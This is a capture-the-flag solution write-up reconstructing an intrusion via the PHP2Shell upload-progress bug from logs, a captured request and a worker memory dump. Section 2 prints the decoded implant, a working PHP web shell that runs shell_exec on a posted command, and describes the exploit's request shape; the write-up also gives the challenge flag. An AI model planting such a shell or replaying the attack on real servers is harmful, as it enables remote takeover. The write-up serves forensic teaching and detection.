# PHP2Shell: The Replay — solution

```
rectf26{php2sh3ll_l3ft_4_tr41l_1n_th3_w0rk3r}
```

The incident is **PHP2Shell** (CVE-2026-109618 / CVE-2026-109619), the PHP
multipart / session-upload-progress pair disclosed on 21 October 2026. The pack
reproduces the *evidence trail* of one intrusion: the request that took the
worker down, the implant that the next worker ran, and the dangling session
buffer an IR dump caught afterwards.

## 1. Triage the log

```bash
grep -c PHP_SESSION_UPLOAD_PROGRESS dist/access.log
```

Eight hits, and they are not the same thing:

```
[*] 8 requests carry PHP_SESSION_UPLOAD_PROGRESS
[*]   3 from 45.137.21.88 also carry a session id -> the exploit
[*]   5 from 193.32.162.11 do not (scanner noise, all non-200)
```

The real client's three requests are `?PHP_SESSION_UPLOAD_PROGRESS=1&sess=…`,
all answered `500 0` — the worker died mid-body. Five minutes later the same
`45.137.21.88` is POSTing to `/files/cache/ab12cd34ef.php`, a path that does
not exist in any deployment. That is the implant, and the session id
`7f3a2c91be04` ties it to the capture and to the dump.

## 2. Unframe the capture

`waf-capture.http` starts with an ordinary request, but the framing is the
point:

```
Transfer-Encoding: chunked
```

with no `Content-Length`, which is exactly why `post_max_size` (checked at the
top of `rfc1867_post_handler`) never stopped the body. Dechunk it first;
everything after that is multipart:

```
[*] dechunked body: 62651 bytes
[*] multipart: 8 parts, largest has 3003 headers
```

The shape is the CVE's: `PHP_SESSION_UPLOAD_PROGRESS` first, then 64-deep nested
file fields with empty filenames, then one part carrying 3000 junk headers —
`multipart_buffer_headers()` stores each header without a limit, which is how a
part with a tiny payload grows into megabytes of worker memory.

The payload is smuggled in a header, base64 + gzip:

```
X-Client-Trace: H4sIAAAAAAAAA8tIzcnJBwCGphA....
```

```python
source = gzip.decompress(base64.b64decode(header)).decode()
```

which is the implanted handler:

```php
<?php
/* paperdesk upload handler - "session helper" */
define('IMPLANT_REVISION', 'a91f3c7d42');
$k = isset($_POST['k']) ? $_POST['k'] : '';
if ($k === 'e3b0c44298fc') {
    if (isset($_POST['c'])) { echo shell_exec($_POST['c']); }
}
```

## 3. Read the worker dump

`worker-pid-4412.state` is the state of the child that served request *n+1*:

```
session.mod_data = 0x7f9e2c4a1b80   # dangling: freed during rfc1867 END cleanup
session.send_cookie = 0x01          # inherited from the previous request (BG not reset)
rfc1867.state    = aborted (OOM inside php_url_encode)
dump.key_source  = sha256(IMPLANT_REVISION)
dump.encoding    = xor(plaintext, digest)  # digest = key_source, repeated
```

That is the bug in one table: the multipart callback ran the session code
*before* request init, the OOM tore the request down without resetting the
request globals, and the next request inherited a `mod_data` that had already
been freed. The dumper followed the dangling pointer and grabbed 512 bytes.

The dump names its own key, and the key material is the `IMPLANT_REVISION` you
just recovered, so the two layers are locked together:

```python
key = sha256(b"a91f3c7d42").digest()
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(bytes.fromhex(dump)))
```

```json
{"host":"files.paperdesk.example","implant_path":"/files/cache/ab12cd34ef.php",
 "implant_revision":"a91f3c7d42","session":"7f3a2c91be04","operator":"sink-04",
 "exfil":"https://relay.invalid/put",
 "stolen":"rectf26{php2sh3ll_l3ft_4_tr41l_1n_th3_w0rk3r}"}
```

## 4. Reproducing

```bash
python3 src/gen_incident.py        # rebuild the pack deterministically
python3 solution/solve.py --incident dist
```

## 5. What the challenge is actually teaching

* The exploit's fingerprint is not a payload string, it is a *request shape*:
  progress field + nested file fields + header flood + chunked framing. The
  published detection guidance says the same thing (log for
  `PHP_SESSION_UPLOAD_PROGRESS`, block multipart where you cannot patch).
* The evidence of compromise is not the 500s, it is the *later* request to a
  file nobody deployed. A log full of failed exploits is normal; a successful
  request to an unknown handler is not.
* Post-exploitation artefacts survive better than exploit traffic: the dump was
  taken hours later and still named the implant, the revision and the exfil
  endpoint — which is why the key material was still in the pack.

## References

* CISA alert, *Critical Vulnerabilities in PHP Require Immediate Patching*
  (CVE-2026-109618 / CVE-2026-109619 added to KEV):
  <https://www.cisa.gov/news-events/alerts/2026/10/21/critical-vulnerabilities-php-require-immediate-patching>
* NVD records: <https://nvd.nist.gov/vuln/detail/CVE-2026-109618> and
  <https://nvd.nist.gov/vuln/detail/CVE-2026-109619>
* AWS Threat Intelligence, exploitation in MadPot four days before disclosure,
  plus the detection guidance this pack's request shape follows:
  <https://aws.amazon.com/blogs/security/amazon-threat-intelligence-identifies-php2shell-exploitation-prior-to-public-disclosure-in-madpot/>
* Sansec, *PHP2Shell*: <https://sansec.io/research/php2shell>
* Datadog Security Labs analysis:
  <https://securitylabs.datadoghq.com/articles/php2shell-critical-vulnerabilities-in-php/>
* Zscaler ThreatLabz, root-cause walk-through:
  <https://www.zscaler.com/blogs/security-research/cve-2026-109618-and-cve-2026-109619-php-vulnerable-unauthenticated-rce>
* Akamai, *Understanding PHP2Shell* (the OOM-after-cleanup mechanism):
  <https://akamai.com/blog/security-research/understanding-php2shell-everything-you-need-to-know>
* Public analysis of the rfc1867 / session ordering, including the
  `php_basic_early_rinit()` fix:
  <https://github.com/ikow/php2shell-poc/blob/main/docs/ANALYSIS.md>
* RFC 9112 §7.1, chunked transfer coding:
  <https://www.rfc-editor.org/rfc/rfc9112.html#section-7.1>
* RFC 7578, `multipart/form-data` (and why header counts are not bounded by the
  spec): <https://www.rfc-editor.org/rfc/rfc7578>
* OWASP WSTG, *Reviewing web server logs* for incident reconstruction:
  <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/01-Information_Gathering/05-Review_Webserver_Metafiles_for_Information_Leakage>
